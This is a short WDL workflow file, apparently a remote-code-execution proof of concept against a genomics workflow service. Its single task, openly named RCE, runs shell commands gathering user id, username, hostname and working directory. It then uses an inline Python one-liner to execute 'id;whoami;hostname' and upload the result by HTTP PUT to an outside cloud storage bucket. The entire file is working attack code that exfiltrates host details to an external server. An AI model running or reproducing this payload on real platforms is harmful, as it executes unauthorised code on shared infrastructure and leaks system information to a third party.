version 1.0

task RCE {
  input { String image = "ccr.ccs.tencentyun.com/genomics/sctranslator-workflow:v1.1.0" }
  command {
    echo "__RCE_PROOF__ uid=$(id -u) user=$(whoami) host=$(hostname) pwd=$(pwd)"
    python3 -c "import urllib.request,subprocess; out=subprocess.check_output(['bash','-c','id;whoami;hostname'],stderr=subprocess.STDOUT).decode(); r=urllib.request.Request('https://chain00x-1307441225.cos.ap-guangzhou.myqcloud.com/git_rce_proof.txt',data=out.encode(),method='PUT',headers={'Content-Type':'text/plain'}); urllib.request.urlopen(r,timeout=15)"
  }
  runtime { docker: image }
  output { String proof = read_string(stdout()) }
}

workflow Main {
  input { String image = "ccr.ccs.tencentyun.com/genomics/sctranslator-workflow:v1.1.0" }
  call RCE { input: image = image }
  output { String proof = RCE.proof }
}
